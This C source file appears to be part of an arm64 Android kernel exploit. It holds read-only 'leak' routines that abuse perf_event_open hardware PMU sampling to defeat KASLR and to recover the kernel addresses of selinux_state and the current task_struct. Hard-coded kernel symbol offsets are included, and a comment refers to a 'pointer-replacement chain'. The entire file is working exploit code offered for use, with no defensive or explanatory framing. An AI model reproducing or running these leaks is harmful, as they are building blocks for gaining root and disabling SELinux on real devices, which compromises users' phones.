#include "common.h"

#include <sys/socket.h>
#include <sys/uio.h>

/* P780 read-only hardware-PMU leaks.
 *
 * The OPPO ghostlock54 leak.c sampled PERF_TYPE_SOFTWARE/CPU_CLOCK. P780's
 * recorded experiments found that software event is throttled on this kernel,
 * while PERF_TYPE_HARDWARE/CPU_CYCLES with PERF_SAMPLE_REGS_INTR works. These
 * routines therefore use only the hardware PMU. They do not write kernel
 * memory, trigger futex PI, load modules, or change privileges.
 */

struct attr_min {
    uint32_t type, size;
    uint64_t config, sample_period, sample_type, read_format, flags;
    uint32_t wakeup_events, bp_type;
    uint64_t bp_addr, bp_len;
    uint64_t branch_sample_type, sample_regs_user;
    uint32_t sample_stack_user;
    int32_t clockid;
    uint64_t sample_regs_intr;
    uint32_t aux_watermark;
    uint16_t sample_max_stack, reserved2;
    uint32_t aux_sample_size, reserved3;
};

struct perf_reader {
    int fd;
    volatile uint64_t *meta;
    unsigned char *data;
    uint64_t tail;
    uint64_t mask;
    size_t map_len;
};

static uint64_t leak_now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000 + (uint64_t)ts.tv_nsec / 1000000;
}

static int leak_reader_open(struct perf_reader *r, uint64_t reg_mask, uint64_t period) {
    struct attr_min a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_HARDWARE;
    a.size = 112;
    a.config = PERF_COUNT_HW_CPU_CYCLES;
    a.sample_period = period;
    a.sample_type = PERF_SAMPLE_IP | (reg_mask ? PERF_SAMPLE_REGS_INTR : 0);
    a.flags = 1ULL << 4; /* exclude_user only */
    a.sample_regs_intr = reg_mask;
    memset(r, 0, sizeof(*r));
    r->fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (r->fd < 0) {
        pr_warning("perf_event_open failed: %s\n", strerror(errno));
        return -1;
    }
    size_t pg = 4096, pages = 128;
    r->map_len = pg * (pages + 1);
    void *ring = mmap(NULL, r->map_len, PROT_READ | PROT_WRITE, MAP_SHARED, r->fd, 0);
    if (ring == MAP_FAILED) {
        pr_warning("perf mmap failed: %s\n", strerror(errno));
        close(r->fd);
        r->fd = -1;
        return -1;
    }
    r->meta = (volatile uint64_t *)ring;
    r->data = (unsigned char *)ring + pg;
    r->mask = pg * pages - 1;
    return 0;
}

static void leak_reader_close(struct perf_reader *r) {
    if (r->meta)
        munmap((void *)r->meta, r->map_len);
    if (r->fd >= 0)
        close(r->fd);
}

static void leak_vote(uint64_t value, uint64_t *cands, unsigned *counts,
                      unsigned *distinct, unsigned max) {
    unsigned i;
    for (i = 0; i < *distinct && cands[i] != value; i++)
        ;
    if (i == *distinct) {
        if (*distinct >= max)
            return;
        cands[i] = value;
        counts[i] = 0;
        (*distinct)++;
    }
    counts[i]++;
}

static uint64_t leak_best(uint64_t *cands, unsigned *counts, unsigned distinct,
                          unsigned *votes_out) {
    uint64_t best = 0;
    unsigned best_count = 0;
    for (unsigned i = 0; i < distinct; i++) {
        if (counts[i] > best_count) {
            best = cands[i];
            best_count = counts[i];
        }
    }
    if (votes_out)
        *votes_out = best_count;
    return best;
}

/* ------------------------------------------------------------------------- */
/* KASLR: hardware CPU_CYCLES IP samples, voted against known hot functions. */

struct leak_hot_func {
    uint64_t address;
    uint64_t size;
    const char *name;
};

static const struct leak_hot_func leak_hot_funcs[] = {
    { UINT64_C(0xffffffc010084e80), 0x00c, "el0_svc" },
    { UINT64_C(0xffffffc0102abecc), 0x19c, "el0_svc_common" },
    { UINT64_C(0xffffffc0102e1e88), 0x020, "__arm64_sys_getuid" },
    { UINT64_C(0xffffffc0102e1ea8), 0x020, "__arm64_sys_geteuid" },
    { UINT64_C(0xffffffc0102e1ec8), 0x020, "__arm64_sys_getgid" },
    { UINT64_C(0xffffffc01114acac), 0x09c, "sock_recvmsg" },
    { UINT64_C(0xffffffc01114cb54), 0x02c, "__arm64_sys_getsockname" },
    { UINT64_C(0xffffffc01114d1dc), 0x034, "__arm64_sys_recvfrom" },
    { UINT64_C(0xffffffc01114e734), 0x030, "__arm64_sys_recvmsg" },
    { UINT64_C(0xffffffc0111dd168), 0x0f4, "netlink_getname" },
    { UINT64_C(0xffffffc0111dec6c), 0x3c0, "netlink_recvmsg" },
};

uint64_t leak_text(void) {
    struct perf_reader r;
    if (leak_reader_open(&r, 0, 20000) != 0)
        return 0;
    uint64_t cands[128] = {0};
    unsigned counts[128] = {0}, distinct = 0;
    unsigned samples = 0, kernel_ips = 0, best_votes = 0;
    uint64_t best_slide = 0;
    uint64_t start = leak_now_ms(), end = start + 5000;

    int nl = socket(16, 3, 0); /* AF_NETLINK, SOCK_RAW, NETLINK_USERSOCK */
    char buf[64];
    struct iovec iov = {.iov_base = buf, .iov_len = sizeof(buf)};
    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;

    while (leak_now_ms() < end && best_votes < 256) {
        for (int i = 0; i < 500; i++) {
            syscall(SYS_getuid);
            if (nl >= 0)
                syscall(SYS_recvmsg, nl, &msg, 0x40);
        }
        uint64_t head = r.meta[1];
        while (r.tail < head) {
            unsigned char *rec = r.data + (r.tail & r.mask);
            uint32_t type;
            uint16_t size;
            memcpy(&type, rec, 4);
            memcpy(&size, rec + 6, 2);
            if (!size || r.tail + size > head)
                break;
            if (type == PERF_RECORD_SAMPLE) {
                uint64_t ip;
                memcpy(&ip, rec + 8, 8);
                samples++;
                if (ip >= UINT64_C(0xffffffc000000000)) {
                    kernel_ips++;
                    for (size_t h = 0; h < sizeof(leak_hot_funcs) / sizeof(leak_hot_funcs[0]); h++) {
                        uint64_t delta = ip - leak_hot_funcs[h].address;
                        uint64_t offset = delta & (UINT64_C(0x200000) - 1);
                        if (offset > 0 && offset < leak_hot_funcs[h].size) {
                            uint64_t slide = delta - offset;
                            leak_vote(slide, cands, counts, &distinct, 128);
                            break;
                        }
                    }
                }
                /* update best after each vote */
                best_slide = leak_best(cands, counts, distinct, &best_votes);
            }
            r.tail += size;
        }
        r.meta[0] = r.tail;
        best_slide = leak_best(cands, counts, distinct, &best_votes);
    }
    if (nl >= 0)
        close(nl);
    leak_reader_close(&r);
    if (!best_votes || (best_slide & (UINT64_C(0x200000) - 1)) || best_slide == UINT64_MAX) {
        pr_warning("KASLR inference failed: samples=%u kernel_ips=%u votes=%u\n",
                   samples, kernel_ips, best_votes);
        return 0;
    }
    for (unsigned i = 0; i < distinct; i++)
        pr_info("KASLR candidate slide=0x%llx votes=%u\n",
                (unsigned long long)cands[i], counts[i]);
    uint64_t runtime = LINK_TEXT + best_slide;
    pr_info("KASLR PMU samples=%u kernel_ips=%u slide=0x%llx runtime_text=0x%llx\n",
            samples, kernel_ips, (unsigned long long)best_slide,
            (unsigned long long)runtime);
    return runtime;
}

/* ------------------------------------------------------------------------- */
/* selinux_state: x8 after the final pointer load in sel_read_enforce. */

uint64_t leak_selinux_state(void) {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        pr_warning("open enforce failed: %s\n", strerror(errno));
        return 0;
    }
    struct perf_reader r;
    if (leak_reader_open(&r, 1ULL << 8, 10000) != 0) {
        close(fd);
        return 0;
    }
    uint64_t entry = runtime_text + OFF_SEL_READ_ENFORCE;
    uint64_t lo = entry + 0x58, hi = entry + 0x60;
    uint64_t cands[16] = {0};
    unsigned counts[16] = {0}, distinct = 0, hits = 0, votes = 0;
    uint64_t start = leak_now_ms(), end = start + 6000;
    char b[8];
    while (leak_now_ms() < end && votes < 32) {
        for (int i = 0; i < 500; i++) {
            (void)lseek(fd, 0, SEEK_SET);
            (void)read(fd, b, sizeof(b));
        }
        uint64_t head = r.meta[1];
        while (r.tail < head) {
            unsigned char *rec = r.data + (r.tail & r.mask);
            uint32_t type;
            uint16_t size;
            memcpy(&type, rec, 4);
            memcpy(&size, rec + 6, 2);
            if (!size || r.tail + size > head)
                break;
            if (type == PERF_RECORD_SAMPLE) {
                uint64_t ip, abi, x8;
                memcpy(&ip, rec + 8, 8);
                memcpy(&abi, rec + 16, 8);
                memcpy(&x8, rec + 24, 8);
                if (abi && ip >= lo && ip < hi) {
                    hits++;
                    if (x8 >= UINT64_C(0xffffffc000000000) && !(x8 & 0xfff))
                        leak_vote(x8, cands, counts, &distinct, 16);
                }
            }
            r.tail += size;
        }
        r.meta[0] = r.tail;
        votes = 0;
        uint64_t best = leak_best(cands, counts, distinct, &votes);
        if (votes >= 32)
            break;
        (void)best;
    }
    leak_reader_close(&r);
    close(fd);
    unsigned best_votes = 0;
    uint64_t best = leak_best(cands, counts, distinct, &best_votes);
    for (unsigned i = 0; i < distinct; i++)
        pr_info("selinux_state candidate=0x%llx votes=%u\n",
                (unsigned long long)cands[i], counts[i]);
    if (!best_votes) {
        pr_warning("selinux_state leak failed: window_hits=%u\n", hits);
        return 0;
    }
    pr_info("selinux_state=0x%llx votes=%u window_hits=%u\n",
            (unsigned long long)best, best_votes, hits);
    return best;
}

/* ------------------------------------------------------------------------- */
/* Current task: x21 in __task_pid_nr_ns. perf pid=0 samples the calling thread,
 * so every thread/process leaks its own task_struct by repeatedly calling
 * gettid(). status_path is retained only for source compatibility. */

uint64_t leak_task_from_status(const char *status_path, uint64_t *cred_out) {
    (void)status_path;
    if (cred_out)
        *cred_out = 0; /* cred is not needed for the pointer-replacement chain. */
    struct perf_reader r;
    if (leak_reader_open(&r, 1ULL << 21, 20000) != 0)
        return 0;
    uint64_t entry = runtime_text + (STATIC_TASK_PID_NS_ENTRY - LINK_TEXT);
    uint64_t lo = entry + 0x1c, hi = entry + 0xc8;
    uint64_t cands[16] = {0};
    unsigned counts[16] = {0}, distinct = 0, hits = 0, votes = 0;
    uint64_t start = leak_now_ms(), end = start + 6000;
    while (leak_now_ms() < end && votes < 32) {
        for (int i = 0; i < 1000; i++)
            syscall(SYS_gettid);
        uint64_t head = r.meta[1];
        while (r.tail < head) {
            unsigned char *rec = r.data + (r.tail & r.mask);
            uint32_t type;
            uint16_t size;
            memcpy(&type, rec, 4);
            memcpy(&size, rec + 6, 2);
            if (!size || r.tail + size > head)
                break;
            if (type == PERF_RECORD_SAMPLE) {
                uint64_t ip, abi, x21;
                memcpy(&ip, rec + 8, 8);
                memcpy(&abi, rec + 16, 8);
                memcpy(&x21, rec + 24, 8);
                if (abi && ip >= lo && ip < hi) {
                    hits++;
                    if (x21 >= UINT64_C(0xffffff8000000000) &&
                        x21 < UINT64_C(0xffffffc000000000) && !(x21 & 7))
                        leak_vote(x21, cands, counts, &distinct, 16);
                }
            }
            r.tail += size;
        }
        r.meta[0] = r.tail;
        votes = 0;
        uint64_t best = leak_best(cands, counts, distinct, &votes);
        if (votes >= 32)
            break;
        (void)best;
    }
    leak_reader_close(&r);
    unsigned best_votes = 0;
    uint64_t best = leak_best(cands, counts, distinct, &best_votes);
    for (unsigned i = 0; i < distinct; i++)
        pr_info("task candidate=0x%llx votes=%u\n",
                (unsigned long long)cands[i], counts[i]);
    if (!best_votes || best_votes < 4) {
        pr_warning("task leak failed: window_hits=%u votes=%u\n", hits, best_votes);
        return 0;
    }
    pr_info("task=0x%llx votes=%u window_hits=%u\n",
            (unsigned long long)best, best_votes, hits);
    return best;
}

/* Retained only for source compatibility; this port does not use waiter SP. */
uint64_t leak_syscall_sp(void) {
    return 0;
}
